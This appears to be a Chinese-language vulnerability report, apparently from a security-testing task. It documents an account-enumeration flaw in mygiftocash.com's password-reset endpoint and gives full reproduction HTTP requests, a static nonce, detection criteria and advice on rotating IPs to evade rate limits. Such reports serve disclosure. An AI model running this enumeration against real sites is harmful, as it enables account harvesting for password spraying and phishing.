# mygiftocash.com /reset-password/ request_reset 邮箱存在性差分枚举 oracle

## 漏洞类型
info-leak / account enumeration（响应差分账号枚举 oracle），severity=low

## 原理
自定义找回密码端点 `/reset-password/` 的 `request_reset` 分支对「已注册邮箱」返回 step2 验证码输入表单（页面含 `name="reset_code"`），对「未注册邮箱」返回 `"Reset Failed / No account found with this email address."`。两者均为 HTTP 200，但响应内容与长度稳定可区分（实测 396692B vs 391765B），无需任何凭据即可逐条判定任意邮箱是否为本站账号。可用于口令喷洒/钓鱼前的账号收割。

## 前置条件
- 无需登录；nonce 无复用限制：隐藏域 `gifto_reset_nonce` 为页面静态值（实测 `5b60618ca9`），GET 页面即得，不用先注册会话。
- 目标可匿名访问 `/reset-password/`。

## 复现步骤
1) 获取静态 nonce 与表单结构：
```
GET https://mygiftocash.com/reset-password/
→ HTTP 200，隐藏域 gifto_reset_nonce=5b60618ca9，action=request_reset
```

2) 未注册邮箱 → 返回专属错误且不建立重置记录：
```
POST https://mygiftocash.com/reset-password/
Host: mygiftocash.com
Content-Type: application/x-www-form-urlencoded

action=request_reset&gifto_reset_nonce=5b60618ca9&user_email=zzz_nouser_5440@fldubai.com&_wp_http_referer=/reset-password/
→ HTTP 200，len=391765，"Reset Failed / No account found with this email address."，无 name="reset_code"
```

3) 已注册邮箱 → 返回 step2 验证码表单，形成可稳定区分的枚举 oracle：
```
POST https://mygiftocash.com/reset-password/
Host: mygiftocash.com
Content-Type: application/x-www-form-urlencoded

action=request_reset&gifto_reset_nonce=5b60618ca9&user_email=gc544072vo1pwj@fldubai.com&_wp_http_referer=/reset-password/
→ HTTP 200，len=396692，页面含 step2 验证码表单（name="reset_code"）
```

## 判据（优先级从高到低）
1. 不存在：页面含 `No account found with this email address.` 且**不含** `name="reset_code"`。
2. 存在：页面含 step2 验证码表单 `name="reset_code"`。
3. 辅助：页面长度差约 5KB 稳定（391765 vs 396692），但长度会随站点内容漂移，仅作辅助信号。

## 失败时的常见原因
- nonce 变化/站点更新：重新 GET 页面解析当前 `gifto_reset_nonce`（正常情况下它是静态值）。
- WAF/限速：降低频率、单线程、按 IP 轮换；表单 POST 无 Cookie 依赖，换 IP 不影响判据。
- 站点改造成统一提示：若未注册邮箱也开始返回 step2 表单或同一提示，则 oracle 失效（证伪条件，复用时先跑一组存在/不存在对照确认）。
- 响应长度阈值随页面内容变化，勿以固定字节数为准，以关键词为准。

## 佐证 step2 是真实业务分支（非统一拦截）
已注册测试账号提交后邮箱收到 6 位验证码 639764（一次性、已过期），`confirm_reset` 提交该码 → HTTP 302 `Location: https://mygiftocash.com/user-dashboard/`；复测第二个既有账号同样返回 step2=true。

## 实测环境（provenance）
macOS 控制机，2026-11-05 05:10-05:25 CST，Python requests（trust_env=False）+ 源站直连 203.161.61.2:443（Host 头 mygiftocash.com），工作目录 data/tasks/33/i5440。测试邮箱 fldubai.com 系本次任务自注册测试账号。